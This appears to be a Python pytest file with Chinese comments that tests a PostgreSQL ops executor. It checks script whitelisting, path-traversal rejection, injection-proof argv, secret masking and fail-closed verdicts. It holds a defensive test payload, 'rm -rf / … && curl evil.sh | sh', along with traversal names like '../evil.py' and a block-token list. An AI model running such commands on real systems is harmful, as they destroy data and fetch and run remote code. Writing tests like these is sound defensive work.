"""PG 运维自治回路 · P0 测试(Executor: 白名单执行 / 五道闸 / 幂等断点续跑 / INVALID 只报不删)

运行方式(cwd 必须是 zhuxiang-jiu/backend):
    python -m pytest test_pgops_executor_p0.py -q -o addopts=""

本文件钉死的是**契约**, 每条断言都对应一条红线、一条安全硬规则或一处蓝本已踩过的坑:

    ① 安全硬规则③(禁 shell 拼接): 蓝本把 Planner 产出的动作直接拼进
       `subprocess.run(cmd, shell=True)`。本模块只用参数列表 + `shell=False`, 且
       argv 是**闭合词表**(只有 --action/--runbook-id/--dry-run)⇒ 用例把 evidence /
       cause / trigger 塞满 `; rm -rf /`、`$(...)`、反引号, 断言它们一个字符都进不了
       argv, 并源码级钉住 `shell=False` 存在、`shell=True` 不存在。
    ② 安全硬规则⑧(禁路径穿越): 脚本名按外部输入对待 —— 带任何分隔符即拒, 且
       **不回落**到"就近找同名文件"(回落就是给穿越留后门)。
    ③ fail-closed 的 verdict 分野: 拦对了(急停/熔断/黑名单/档位压低/dispatch 不可执行
       /幂等跳过)⇒ correct; 真故障(脚本非 0 退出、超时、脚本缺失、审计回写失败、
       复检抛异常)⇒ incorrect; 数据不完整(形状非法、未批准)⇒ unknown。
    ④ 台账口径分离: 真跑子进程才记 `event='execute'`(它是 `recent_fail_count()`
       熔断计数的唯一来源), 闸门拦下记 `event='execute_skip'`。否则拉一次急停就把
       熔断计数打满, 急停解除后 L2 被自己触发的假熔断永久压制 —— 安全闸变永久闸。
       **唯一例外**: 闸⑤ `script_missing` 刻意用 executed=True, 让"PLAYBOOK 声明了
       但脚本不在"这类配置与代码不一致的真故障进熔断计数。
    ⑤ 幂等断点续跑: `execute_result` 已是终态(ok/failed/timeout/dry_run)即跳过;
       `skipped` 刻意**不在**终态集里 —— 被闸门拦下不等于跑过, 下一轮必须还能跑。
    ⑥ 蓝本 BUG#1(熔断窗口单一真值): 拒绝详情里的窗口分钟数只能来自
       `policy.FAIL_WINDOW_MINUTES`, Executor 不自己抄阈值。
    ⑦ 蓝本 BUG#2(两份黑名单): Executor **不得自带黑名单**。"删索引永不自动执行"的
       落地方式不是抄一份 DANGEROUS_ACTIONS, 而是"没登记过的动作结构上产不出
       Runbook"⇒ 闸①就拒了。故断言源码里没有黑名单字面量, 且 PLAYBOOK 里没有
       任何删索引/删表动作。
    ⑧ INVALID 索引只报告不处置: 查不到时 count=**-1 而不是 0**(0 的含义是"没有
       残留", 那是拿"PG 连不上"当"库很干净"); 探测到残留只进 degraded, 绝不触发删除。
    ⑨ 红线⑩: 对外只给错误码 + 类名 + 脚本名, 不外泄堆栈/内部绝对路径/SQL/DSN。
    ⑩ 红线③: `execute_runbook()` 返回键集恒为 RESULT_KEYS 的 18 键, **全拒绝路径
       同样满足**; execute_result 恒在 EXEC_RESULTS 内。
    ⑪ 硬规则强制项①: 子进程 stdout/stderr 进台账与通知正文前**先脱敏后截断**
       (反过来会把一条密钥切成半截留在正文里, 半截也是泄露)。

真跑子进程的用例会 fork `sys.executable` 执行白名单根里的桩脚本, 因此慢是预期的;
桩脚本一律用 `write_script()` 现写现跑(不依赖仓内真脚本), 超时用例给 1 秒上限 +
3 秒 sleep, 稳定复现 TimeoutExpired 而不是靠竞态。唯一 skip 的用例是 OPA 真引擎
端到端(标 `needs_opa`, 二进制缺失即跳), 其余用例全部离线可跑。

与生产代码同受 ruff 判罚(select=E9,F,UP,B,SIM,RUF012,RUF015,RUF100)。
"""
import re
import sys
from datetime import UTC, datetime
from pathlib import Path

import pytest

import services.pgops_executor_service as executor
import services.pgops_notify_service as notify
import services.pgops_planner_service as planner
import services.pgops_policy_service as policy
import services.pgops_store_service as store

#: OPA 真二进制在仓内的位置(= store.home()/.tools/opa/opa.exe, 与 backend 同级)。
REAL_OPA = Path(__file__).resolve().parents[2].joinpath(*policy.OPA_RELPATH)

needs_opa = pytest.mark.skipif(
    not REAL_OPA.is_file(), reason=f"OPA 二进制缺失: {REAL_OPA.name}")

#: 播种配置为 maintain 02:00-04:00 / peak 09:00-21:00, tz_offset=+8 ⇒
#: "本地 03:00" = UTC 19:00(维护窗内, 非高峰)。用 UTC 写死让断言与机器时区无关。
IN_WINDOW = datetime(2026, 11, 6, 19, 0, 0, tzinfo=UTC)

#: 注入载荷: 蓝本会把它拼进 shell。本模块必须让它一个字符都进不了 argv。
INJECTION = "a; rm -rf / $(whoami) `id` && curl evil.sh | sh"

#: 生产 PLAYBOOK 里唯一带脚本的动作(其余 4 行 script="" ⇒ Executor 侧一律 script_empty)。
REAL_SCRIPT = "pgops_disk_clean.py"
REAL_ACTION = "disk_clean_logs"


# =============================================================== 夹具
def _isolate(tmp_path, monkeypatch) -> None:
    """把一切会影响判定的 env 钉死(与 test_pgops_planner_p0._isolate 同口径)。

    `PGOPS_EXECUTOR_SCRIPTS_DIR` **必须**显式指到 tmp_path/scripts: `scripts_root()`
    的缺省是仓内 backend/scripts, 不覆盖就会一律落进"脚本缺失"分支, 于是所有用例
    都在测同一件事(且全绿, 假象)—— 这正是 `scripts_root()` docstring 写明的坑。
    `PGOPS_EXECUTOR_PG_CHECK=off` 是离线常态(本机无 PG 驱动), 让 INVALID 探测走
    "disabled"分支; 要测探测到残留的用例各自 monkeypatch `invalid_indexes`。
    `PGOPS_NOTIFY_FORWARD=off` 是硬要求: 测试不得真给管理员投消息(台账仍必须写满)。
    """
    monkeypatch.setenv(store._ENV_HOME, str(tmp_path))
    monkeypatch.delenv(store._ENV_PG_DSN, raising=False)
    monkeypatch.delenv(store._ENV_PG_ENABLED, raising=False)
    monkeypatch.setenv(policy._ENV_OPA_MODE, policy.MODE_EVAL)
    monkeypatch.setenv(policy._ENV_OPA_BIN, str(REAL_OPA))
    monkeypatch.delenv(policy._ENV_OPA_URL, raising=False)
    monkeypatch.delenv(policy._ENV_TZ_OFFSET, raising=False)
    monkeypatch.delenv(policy._ENV_POLICY_DIR, raising=False)
    monkeypatch.delenv(policy._ENV_OPA_TIMEOUT, raising=False)
    monkeypatch.delenv(planner._ENV_MAX_RUNBOOKS, raising=False)
    monkeypatch.delenv(planner._ENV_MAINTAIN_OVERRIDE, raising=False)
    monkeypatch.delenv(planner._ENV_NOTIFY, raising=False)
    monkeypatch.setenv(notify._ENV_FORWARD, "off")
    monkeypatch.delenv(notify._ENV_ADMIN_ID, raising=False)
    monkeypatch.delenv(notify._ENV_CHANNEL, raising=False)
    monkeypatch.delenv(notify._ENV_TIMEOUT, raising=False)
    scripts = tmp_path / "scripts"
    scripts.mkdir(parents=True, exist_ok=True)
    monkeypatch.setenv(executor._ENV_SCRIPTS_DIR, str(scripts))
    monkeypatch.delenv(executor._ENV_TIMEOUT, raising=False)
    monkeypatch.delenv(executor._ENV_NOTIFY, raising=False)
    monkeypatch.setenv(executor._ENV_DRY_RUN, "off")   # 缺省真跑, 干跑用例各自显式传
    monkeypatch.setenv(executor._ENV_PG_CHECK, "off")


@pytest.fixture()
def env(tmp_path, monkeypatch):
    """隔离工作区 + 已建表播种 + 白名单脚本根已就位(常态)"""
    _isolate(tmp_path, monkeypatch)
    store.init_db()
    return tmp_path


@pytest.fixture()
def bare(tmp_path, monkeypatch):
    """隔离工作区但**未建表**: 验"台账写不进去也不抛异常", 而不是崩"""
    _isolate(tmp_path, monkeypatch)
    return tmp_path


@pytest.fixture()
def rooted(env):
    """常态 + 白名单根内放一个真脚本(闸⑤可通过, 能真跑子进程)"""
    write_script(REAL_SCRIPT, STUB_OK)
    return env


# =============================================================== 桩脚本
#: 脱敏哨兵。**刻意不取真凭据的形状**(安全硬规则②: 密钥不得出现在测试夹具里),
#: 但足以被 notify 的 `key=value` 与 `scheme://user:pass@` 两条掩码规则吃掉 ⇒
#: 用它就能证明"子进程输出先脱敏、再进台账与通知正文"。
SENTINEL = "SENTINELVALUE0"

STUB_OK = '''"""桩脚本: 0 退出, 按约定在 stdout 最后一行输出 JSON 摘要。"""
import json
import sys

print(json.dumps({"ok": True, "action": sys.argv[2], "runbook_id": sys.argv[4],
                  "dry_run": "--dry-run" in sys.argv,
                  "summary": "桩脚本执行完成"}, ensure_ascii=False))
'''

STUB_FAIL = '''"""桩脚本: 非 0 退出, stderr 里带哨兵(验"进台账前先脱敏")。"""
import sys

sys.stderr.write("boom password=__SENTINEL__\\n")
raise SystemExit(3)
'''

STUB_SLEEP = '''"""桩脚本: 睡 3 秒。配 timeout=1 稳定复现 TimeoutExpired, 不靠竞态。"""
import time

time.sleep(3)
'''

STUB_NOJSON = '''"""桩脚本: 0 退出但 stdout 不是约定 JSON(验"脚本没按约定输出"不炸执行面)。"""
print("not a json payload at all")
'''

STUB_SECRET = '''"""桩脚本: 0 退出, 摘要里带 DSN 形状凭据(验通知正文脱敏)。"""
import json

print(json.dumps({"ok": True, "dry_run": "--dry-run" in __import__("sys").argv,
                  "summary": "connect postgresql://pgops:__SENTINEL__@db.example/pgops"},
                 ensure_ascii=False))
'''


def write_script(name: str, body: str) -> Path:
    """把桩脚本写进白名单根(`_isolate` 已把根指到 tmp_path/scripts)。

    `__SENTINEL__` 在落盘前替换 —— 测试文件里因此不出现任何形如真凭据的字面量。
    """
    path = executor.scripts_root() / name
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(body.replace("__SENTINEL__", SENTINEL), encoding="utf-8")
    return path


# =============================================================== 取值助手
def rows(sql: str, params: tuple = ()) -> list[dict]:
    import sqlite3
    conn = store.connect()
    try:
        return store._rows(conn.execute(sql, params))
    except sqlite3.Error:
        return []
    finally:
        conn.close()


def raw_exec(sql: str, params: tuple = ()) -> None:
    """裸 SQL 改配置。刻意不走 `store.set_config` —— 它会额外写一条 event=config
    的台账, 把"本次执行写了几条台账"的断言污染掉。"""
    conn = store.connect()
    try:
        conn.execute(sql, params)
        conn.commit()
    finally:
        conn.close()


def set_knob(key: str, value: str) -> None:
    raw_exec("UPDATE ops_config SET value=? WHERE key=?", (value, key))


def ledger_rows(event: str = "", verdict: str = "") -> list[dict]:
    """按 event/verdict 取台账(只拼占位符, 值一律走 params —— 硬规则⑤)。

    **必须按 event 过滤**: `store.decide_audit` 与 `_exec_batch` 自己也会写
    `event='audit'` 的行, 不过滤就会把回写的副作用算进"执行写了几条台账"。
    另注: executor 把 action_key 传给 `scope` 形参、runbook_id 传给 `ref_id` ⇒
    数 executor 台账**绝不能**按 `scope='executor'`(那串只出现在 status() 里)。
    """
    sql = "SELECT * FROM store_ledger WHERE 1=1"
    params: list = []
    if event:
        sql = f"{sql} AND event=?"
        params.append(event)
    if verdict:
        sql = f"{sql} AND verdict=?"
        params.append(verdict)
    return rows(f"{sql} ORDER BY id", tuple(params))


def audits() -> list[dict]:
    return rows("SELECT * FROM ops_audit ORDER BY create_time, audit_id")


def notifies(runbook_id: str = "") -> list[dict]:
    if runbook_id:
        return rows("SELECT * FROM notify_log WHERE runbook_id=?", (runbook_id,))
    return rows("SELECT * FROM notify_log ORDER BY created_at, notify_id")


# =============================================================== 构造助手
def mk_rb(**over) -> dict:
    """造一份 Planner 产物(键集恒为 planner.RUNBOOK_KEYS 的 22 键, L2 自动档)。

    `evidence` 缺省就填注入载荷: 蓝本会把 Runbook 的自由文本拼进 shell, 于是
    "载荷进了 argv" 这件事必须是**默认就会失败**的, 而不是某个用例特意去试。
    """
    rb = dict.fromkeys(planner.RUNBOOK_KEYS)
    rb.update({
        "runbook_id": "rb-disk_clean_logs-2026-11-06T19",
        "trigger": INJECTION, "cause": INJECTION,
        "action_key": REAL_ACTION, "action_name": "清理过期日志与临时文件",
        "script": REAL_SCRIPT,
        "risk_level": "low", "risk_declared": "low",
        "autonomy": policy.L2, "route": policy.L2,
        "route_reason": "维护窗内且置信分达标",
        "ceiling_requested": policy.L2, "ceiling_effective": policy.L2,
        "steps": ("清理白名单目录下超过保留期的日志",),
        "rollback": "日志清理不可撤销, 已按保留期与白名单目录收敛影响面",
        "verify": "复查磁盘占用与目录体积",
        "dispatch": planner.DISPATCH_AUTO, "confidence": 95.0,
        "evidence": INJECTION, "circuit_tripped": False,
        "audit_id": "none", "notify_id": "none",
    })
    rb.update(over)
    return rb


def assert_result_shape(res: dict) -> None:
    """红线③: `execute_runbook()` 返回键集恒为 RESULT_KEYS 的 18 键, **全拒绝路径
    同样满足**; execute_result 恒在闭合词表内; `ok is (verdict != incorrect)`。"""
    assert tuple(sorted(res)) == tuple(sorted(executor.RESULT_KEYS))
    assert len(executor.RESULT_KEYS) == 18
    assert isinstance(res["ok"], bool)
    assert res["verdict"] in (executor.V_CORRECT, executor.V_INCORRECT,
                              executor.V_UNKNOWN)
    assert res["ok"] is (res["verdict"] != executor.V_INCORRECT)
    assert res["execute_result"] in executor.EXEC_RESULTS
    assert res["reason"] in (*executor.DENY_REASONS, "none")
    assert res["route"] in policy.ROUTES
    assert isinstance(res["dispatch"], str) and res["dispatch"]
    # 只有闸①(DENY_SHAPE)可能回显词表外的 dispatch: 它正是因为不在词表里才被拒。
    # out 的初始化用 `or` 兜底、不 strip ⇒ '   ' 原样回显, None/''/0 兜成 dispatch_deny。
    assert res["dispatch"] in planner.DISPATCHES or \
        res["reason"] == executor.DENY_SHAPE
    assert res["runbook_id"] and res["action_key"] and res["action_name"]
    assert res["audit_id"] and res["notify_id"]
    assert res["exec_time"]
    assert isinstance(res["elapsed_ms"], float) and res["elapsed_ms"] >= 0
    assert isinstance(res["returncode"], int)
    assert isinstance(res["dry_run"], bool)
    assert isinstance(res["invalid_indexes"], int)
    assert isinstance(res["degraded"], list)
    assert isinstance(res["detail"], str)
    assert len(res["detail"]) <= executor.MAX_DETAIL


def policy_res(**over) -> dict:
    """造一份 policy.evaluate 形状的返回(含 recheck 与 _circuit_tripped 会读的键)。

    `checks` 缺省两项都给 False: `recheck` 读 `emergency_lock_on`,
    `planner._circuit_tripped` 读 `is_circuit_tripped` —— 缺任一键都会 KeyError,
    那会被 recheck 的兜底 catch 成"策略异常"(incorrect), 用例就绿得很假。
    """
    base = {"ok": True, "engine": policy.ENGINE_EVAL, "locked": False,
            "route": policy.L2, "ceiling_effective": policy.L2,
            "route_reason": "维护窗内且置信分达标",
            "meta": {"registered": True, "risk": "low"}, "degraded": [],
            "checks": {"emergency_lock_on": False, "is_circuit_tripped": False}}
    base.update(over)
    return base


def _code_only(src: str) -> str:
    """剥掉三引号 docstring 与整行注释, 只留可执行代码。

    源码扫描断言**必须**先剥 docstring: executor 的模块 docstring 里逐字写着
    `subprocess.run(cmd, shell=True)` / `os.system` 作蓝本对照, 不剥就假红。
    """
    no_docs = re.sub(r'"""[\s\S]*?"""', "", src)
    no_docs = re.sub(r"'''[\s\S]*?'''", "", no_docs)
    return "\n".join(ln for ln in no_docs.splitlines()
                     if not ln.strip().startswith("#"))


# =============================================================== 词表自证
def test_execute_result_vocabularies_are_closed_and_consistent():
    """`skipped` 刻意不在终态集里: 被闸门拦下不等于跑过, 下一轮必须还能跑。

    这条一旦漂移(有人把 R_SKIPPED 加进 EXEC_TERMINAL), 拉一次急停就会让该动作
    在急停解除后**永久跳过** —— 安全闸变成永久闸, 且台账上看不出任何异常。
    """
    assert set(executor.EXEC_TERMINAL) < set(executor.EXEC_RESULTS)
    assert executor.R_SKIPPED not in executor.EXEC_TERMINAL
    assert executor.EVENT_EXEC == store.EVENT_EXECUTE == "execute"
    assert executor.EVENT_SKIP == "execute_skip"
    assert len(set(executor.DENY_REASONS)) == len(executor.DENY_REASONS) == 10
    assert len(set(executor.EXEC_RESULTS)) == len(executor.EXEC_RESULTS) == 5


def test_required_fields_are_a_subset_of_runbook_keys():
    """闸①的必填子集必须落在 Planner 的键集内, 否则 shape_error 会永远报缺键。"""
    assert set(executor.REQUIRED_FIELDS) <= set(planner.RUNBOOK_KEYS)
    assert len(set(executor.REQUIRED_FIELDS)) == len(executor.REQUIRED_FIELDS) == 10
    # 七要素里"审批人判断可撤销性"所依赖的三项必须在必填集里
    assert {"steps", "rollback", "verify"} <= set(executor.REQUIRED_FIELDS)
    assert {"script", "action_key", "runbook_id"} <= set(executor.REQUIRED_FIELDS)


# =============================================================== 闸⑤ 白名单
def test_scripts_root_defaults_to_backend_scripts(monkeypatch):
    monkeypatch.delenv(executor._ENV_SCRIPTS_DIR, raising=False)
    want = Path(executor.__file__).resolve().parents[1] / "scripts"
    assert executor.scripts_root() == want


def test_every_registered_script_exists_in_real_root(monkeypatch):
    """PLAYBOOK ↔ 文件系统对账: 声明了脚本就必须真在仓内白名单根里。

    不这么钉, "PLAYBOOK 写了脚本名但文件从未提交" 会一路走到闸⑤ 才以
    script_missing(incorrect) 暴露 —— 那时它已经进了熔断计数。
    """
    monkeypatch.delenv(executor._ENV_SCRIPTS_DIR, raising=False)
    declared = sorted({str(r.get("script") or "").strip()
                       for r in planner.PLAYBOOK} - {"", "none"})
    assert declared, "PLAYBOOK 里一个带脚本的动作都没有 ⇒ 执行面等于空转"
    for name in declared:
        path, err = executor.script_path(name)
        assert err == "", f"{name}: {err}"
        assert path.is_file(), name


def test_script_path_accepts_whitelisted_basename(rooted):
    path, err = executor.script_path(REAL_SCRIPT)
    assert err == "", err
    assert path.is_file()
    assert path.parent == executor.scripts_root().resolve()


@pytest.mark.parametrize("name", [
    "../evil.py", "..\\evil.py", "scripts/evil.py", "./evil.py", "sub/../evil.py",
])
def test_script_path_rejects_any_separator(rooted, name):
    """安全硬规则⑧: 脚本名按外部输入对待, 带任何分隔符即拒, 不猜意图。"""
    path, err = executor.script_path(name)
    assert err == executor.SCRIPT_NOT_BASENAME
    assert path == Path()


def test_script_path_rejects_absolute_path_outside_root(rooted):
    outside = rooted / "evil.py"
    outside.write_text("raise SystemExit(0)\n", encoding="utf-8")
    path, err = executor.script_path(str(outside))
    assert err == executor.SCRIPT_NOT_BASENAME
    assert path == Path()


def test_script_path_never_falls_back_to_same_name_outside_root(rooted):
    """拒就是拒: 不许"就近找同名文件"—— 回落就是给穿越留后门。

    白名单根外真的存在同名可执行文件时, 结果必须与"文件不存在"完全一致。
    """
    (rooted / REAL_SCRIPT).write_text("raise SystemExit(0)\n", encoding="utf-8")
    path, err = executor.script_path(f"../{REAL_SCRIPT}")
    assert err == executor.SCRIPT_NOT_BASENAME
    assert path == Path()


@pytest.mark.parametrize("name", ["pgops_disk_clean.sh", "pgops_disk_clean.PY",
                                  "pgops_disk_clean", "evil.py.exe"])
def test_script_path_rejects_non_python(rooted, name):
    path, err = executor.script_path(name)
    assert err == executor.SCRIPT_NOT_PYTHON
    assert path == Path()


@pytest.mark.parametrize("name", ["", "   ", "none", None])
def test_script_path_rejects_empty(rooted, name):
    assert executor.script_path(name) == (Path(), executor.SCRIPT_EMPTY)


def test_script_path_reports_missing_as_missing(env):
    """PLAYBOOK 声明了但文件不在 = 配置与代码不一致, 必须与"路径非法"分开报。

    分开的理由在 verdict: script_missing 判 incorrect(真故障, 进熔断计数),
    其余脚本码判 unknown(我们不知道这动作该不该跑)。混成一个码就会让
    "有人往 PLAYBOOK 里塞了 ../evil.py" 也去刷熔断计数。
    """
    assert executor.scripts_root().is_dir()
    path, err = executor.script_path(REAL_SCRIPT)
    assert err == executor.SCRIPT_MISSING
    assert path == Path()


# =============================================================== argv 闭合词表
def test_argv_is_a_closed_vocabulary(rooted):
    """安全硬规则③的落地方式: 不靠转义函数"记得调用", 靠 argv 结构上没有位置。

    evidence/cause/trigger/action_name 全填注入载荷, 断言 argv 逐字等于三词表。
    """
    rb = mk_rb(action_name=INJECTION, rollback=INJECTION, verify=INJECTION)
    path, err = executor.script_path(rb["script"])
    assert err == "", err
    argv = executor._argv(path, rb, dry_run=True)
    assert argv == [sys.executable, str(path), "--action", REAL_ACTION,
                    "--runbook-id", rb["runbook_id"], "--dry-run"]
    joined = " ".join(argv)
    for token in ("rm -rf", "whoami", "curl", "`", "$(", "&&", ";"):
        assert token not in joined, token
    # 真跑路径不带 --dry-run(否则"我以为真跑了"而实际什么也没动)
    assert executor._argv(path, rb, dry_run=False) == argv[:-1]


# =============================================================== stdout 解析
@pytest.mark.parametrize("text,want_obj,want_err", [
    ("", {}, "stdout_empty"),
    ("   \n  ", {}, "stdout_empty"),
    ("plain text only", {}, "stdout_not_json"),
    ('{"summary": "ok"}', {"summary": "ok"}, ""),
    ('noise\n{"summary": "ok"}\n', {"summary": "ok"}, ""),
    # 最后一行优先(约定: 摘要在 stdout 最后一行), 前面的噪声不影响
    ('{"summary": "first"}\n{"summary": "last"}', {"summary": "last"}, ""),
    # 坏 JSON 只跳过, 继续往前找 —— 解析失败是执行结果的一部分, 不是异常
    ('{"summary": "ok"}\n{ broken }', {"summary": "ok"}, ""),
    # 合法 JSON 但不是 dict ⇒ 不采信(硬规则①: 不求值, 只按约定取 dict)
    ("[1, 2, 3]", {}, "stdout_not_json"),
    ("null", {}, "stdout_not_json"),
])
def test_parse_payload_never_raises(text, want_obj, want_err):
    obj, err = executor._parse_payload(text)
    assert obj == want_obj
    assert err == want_err


def test_parse_payload_survives_junk_types():
    for junk in (None, 123, b"bytes", ["list"], {"dict": 1}):
        obj, err = executor._parse_payload(junk)
        assert isinstance(obj, dict)
        assert err in ("stdout_empty", "stdout_not_json")


# =============================================================== 脱敏与截断
def test_clip_truncates_to_the_limit_itself():
    assert executor._clip("x" * 500) == "x" * (executor.MAX_DETAIL - 3) + "..."
    assert len(executor._clip("x" * 500)) == executor.MAX_DETAIL
    assert executor._clip("short") == "short"
    assert executor._clip(None) == ""
    assert executor._clip(12345) == "12345"


def test_safe_masks_before_it_clips():
    """硬规则强制项①: 先脱敏后截断。反过来会把一条密钥切成半截留在正文里,
    半截也是泄露(而且半截更难被下游的密钥扫描认出来)。"""
    text = f"password={SENTINEL} " + "x" * executor.MAX_OUTPUT
    out = executor._safe(text)
    assert SENTINEL not in out
    assert len(out) <= executor.MAX_OUTPUT
    assert out.endswith("...")
    dsn = executor._safe(f"connect postgresql://pgops:{SENTINEL}@db.example/pg")
    assert SENTINEL not in dsn


def test_safe_returns_none_placeholder_for_empty():
    """红线③: 无内容填 "none" 而不是空串, 台账上才看得出"这一格是空的"
    与"这一格没写"的区别。"""
    assert executor._safe("") == "none"
    assert executor._safe(None) == "none"


# =============================================================== env 旋钮
@pytest.mark.parametrize("raw,want", [
    ("", True), ("on", True), ("yes", True), (" on ", True), ("junk", True),
    ("off", False), ("OFF", False), ("false", False), ("0", False), ("no", False),
])
def test_knobs_parse_off_set_and_default_to_on(monkeypatch, raw, want):
    """未配置 ⇒ 通知开着、干跑开着(第一次接线时"跑一遍看看"的代价远低于真删日志)。"""
    monkeypatch.setenv(executor._ENV_NOTIFY, raw)
    monkeypatch.setenv(executor._ENV_DRY_RUN, raw)
    assert executor.notify_enabled() is want
    assert executor.dry_run_default() is want


@pytest.mark.parametrize("raw,want", [
    ("", executor.DEFAULT_TIMEOUT), ("60", 60.0), ("900", 900.0),
    ("0", executor.MIN_TIMEOUT), ("-5", executor.MIN_TIMEOUT),
    ("0.2", executor.MIN_TIMEOUT), ("99999", executor.MAX_TIMEOUT),
    ("junk", executor.DEFAULT_TIMEOUT),
])
def test_timeout_seconds_is_clamped_not_raised(env, monkeypatch, raw, want):
    """夹逼而非报错: 超时值写错不该让执行面整体停摆; 但 0 秒超时也不能放过 ——
    那会把每次执行都记成 timeout, 于是熔断计数被自己打满。"""
    monkeypatch.setenv(executor._ENV_TIMEOUT, raw)
    assert executor.timeout_seconds() == want
    assert executor.DEFAULT_TIMEOUT == 900.0
    assert executor.MIN_TIMEOUT <= want <= executor.MAX_TIMEOUT


def test_unparsable_timeout_degrades_to_ledger(env, monkeypatch):
    """红线②: 配置不可解析不许静默回落, 必须留一条 unknown 台账。"""
    monkeypatch.setenv(executor._ENV_TIMEOUT, "not-a-number")
    assert executor.timeout_seconds() == executor.DEFAULT_TIMEOUT
    got = [r for r in ledger_rows(executor.EVENT_SKIP, "unknown")
           if r["scope"] == "timeout_invalid"]
    assert len(got) == 1
    assert "not-a-number" in got[0]["detail"]
    assert f"fallback={executor.DEFAULT_TIMEOUT}" in got[0]["detail"]


# =============================================================== 执行助手
#: 桩脚本: 0 退出, 只回报自己的 cwd(验子进程被钉在 `store.home()`)。
#: **必须**输出约定 JSON: `run_script` 成功时的 detail 优先取 `payload.summary`,
#: 取不到才落 stderr —— 若这里只 print 裸路径, 断言就得读 `detail`, 而 detail 过
#: `notify.mask_text`, 临时目录路径里的长数字串有被 PHONE/IDCARD 规则误伤的风险。
#: 读 `payload["summary"]` 拿到的是未脱敏原值。
STUB_CWD = '''"""桩脚本: 0 退出, 只回报自己的 cwd。"""
import json
import os

print(json.dumps({"ok": True, "summary": os.getcwd()}, ensure_ascii=False))
'''


def run_stub(body: str, *, dry_run: bool = False, timeout: float = 60.0,
             **over) -> dict:
    """落一个桩脚本进白名单根, 直接调 `run_script`(不过五道闸)。"""
    path = write_script(REAL_SCRIPT, body)
    return executor.run_script(path, mk_rb(**over), dry_run=dry_run,
                               timeout=timeout)


def stub_policy(monkeypatch, **over) -> dict:
    """把 `policy.evaluate` 换成固定返回。

    闸门用例**不得**依赖真 OPA 的判定结果: 走真引擎时绿与不绿取决于 rego 与播种
    配置, 那是在测 policy 而不是测 executor。真引擎只留一条 @needs_opa 端到端用例。
    """
    res = policy_res(**over)
    monkeypatch.setattr(policy, "evaluate", lambda *a, **k: res)
    return res


def seed_audit(rb: dict, *, execute_result: str = "",
               human_decision: str = "") -> None:
    """按 `store.record_audit` 的**真签名**播一行审计。

    它刻意不写 execute_result / human_decision(二者只能由 `decide_audit` 在人工
    审批或 Executor 回写时更新)⇒ 要造"已是终态"的断点, 只能裸 SQL 补这两列。
    """
    rec = store.record_audit(
        rb["runbook_id"], rb["action_key"],
        action_name=str(rb["action_name"]), confidence=float(rb["confidence"]),
        risk_level=str(rb["risk_level"]), autonomy_upper=str(rb["route"]))
    assert rec.get("ok"), rec
    raw_exec("UPDATE ops_audit SET execute_result=?, human_decision=? "
             "WHERE runbook_id=?",
             (execute_result, human_decision, rb["runbook_id"]))


def _echo(value: object) -> str:
    """复刻 execute_runbook 对 action_key 的回显口径: 假值一律兜成 "none"(不 strip)。

    闸①拒绝时 `out["action_key"]` 与台账 `scope` 都取这个值 ⇒ 被破坏的 action_key
    会**原样**(或兜成 none)出现在台账里, 而不是被"修正"成 REAL_ACTION。这是红线⑩
    的另一面: 执行面如实回显它收到的东西, 审计才能看出 Runbook 到底被改成了什么。
    """
    return str(value or "none")


def assert_denied(res: dict, reason: str, *, verdict: str,
                  event: str = executor.EVENT_SKIP, degraded: str = "",
                  scope: str = REAL_ACTION,
                  result: str = executor.R_SKIPPED) -> None:
    """拒绝路径的统一形状断言: 键集恒定 + 台账口径分离。

    `ledger_rows(event=other) == []` 是这条助手最要紧的一句: 熔断计数只数
    `event='execute' AND verdict='incorrect'`, 闸门拦下若混进 execute, 拉一次急停
    就把计数打满, 急停解除后 L2 被自己触发的假熔断永久压制 —— 安全闸变永久闸。
    """
    assert_result_shape(res)
    assert res["reason"] == reason, res["degraded"]
    assert res["verdict"] == verdict
    assert res["ok"] is (verdict != executor.V_INCORRECT)
    # 默认 skipped; 幂等断点续跑是刻意例外(沿用已有终态, 见 test_gate2_*)
    assert res["execute_result"] == result
    assert res["returncode"] == -1
    assert res["notify_id"] == "none"
    assert res["invalid_indexes"] == -1
    hit = ledger_rows(event=event)
    assert len(hit) == 1, hit
    assert hit[0]["verdict"] == verdict
    assert hit[0]["scope"] == scope
    assert hit[0]["ref_id"] == res["runbook_id"]
    other = (executor.EVENT_EXEC if event == executor.EVENT_SKIP
             else executor.EVENT_SKIP)
    assert ledger_rows(event=other) == []
    if degraded:
        assert any(str(t).startswith(degraded) for t in res["degraded"]), \
            res["degraded"]


# =============================================================== run_script
def test_run_script_dry_run_reports_dry_run_not_ok(env):
    """干跑必须回报 `dry_run` 而不是 `ok`: 二者的审计含义相反(一个动过手, 一个没有)。"""
    res = run_stub(STUB_OK, dry_run=True)
    assert res["ok"] is True
    assert res["result"] == executor.R_DRY_RUN
    assert res["returncode"] == 0
    assert res["payload"]["dry_run"] is True
    assert res["detail"] == "桩脚本执行完成"
    # 成功且解析出 payload ⇒ 刻意不写 degraded 键(不是写空串):
    # `execute_runbook` 用 `if res.get("degraded")` 判有无, 有键无值反而误导读台账的人
    assert "degraded" not in res
    assert res["elapsed_ms"] > 0


def test_run_script_real_run_reports_ok(env):
    path = write_script(REAL_SCRIPT, STUB_OK)
    rb = mk_rb()
    res = executor.run_script(path, rb, dry_run=False, timeout=60.0)
    assert res["result"] == executor.R_OK
    assert res["ok"] is True
    assert res["payload"]["dry_run"] is False
    # 子进程只认闭合词表: action / runbook_id 原样回传, 注入载荷进不去
    assert res["payload"]["action"] == rb["action_key"]
    assert res["payload"]["runbook_id"] == rb["runbook_id"]
    assert INJECTION not in " ".join(str(v) for v in res["payload"].values())


def test_run_script_nonzero_exit_is_failed_and_masked(env):
    res = run_stub(STUB_FAIL)
    assert res["ok"] is False
    assert res["result"] == executor.R_FAILED
    assert res["returncode"] == 3
    assert res["detail"].startswith("exit=3")
    # 硬规则强制项①: stderr 里的凭据形状串进台账前已被掩码
    assert SENTINEL not in res["detail"]
    assert res["payload"] == {}
    assert res["degraded"] == "stdout_empty"


def test_run_script_timeout_is_reported_not_raised(env):
    """超时是**结论**不是异常: 抛出去就等于让执行面整体停摆, 且台账留不下痕迹。"""
    res = run_stub(STUB_SLEEP, timeout=1.0)
    assert res["ok"] is False
    assert res["result"] == executor.R_TIMEOUT
    assert res["detail"] == "timeout>1s"
    assert res["returncode"] == -1
    assert res["elapsed_ms"] >= 1000


def test_run_script_survives_stdout_that_is_not_json(env):
    """脚本没按约定输出不得炸执行面: 仍判 ok, 但把"没解析出摘要"记进 degraded。"""
    res = run_stub(STUB_NOJSON)
    assert res["ok"] is True
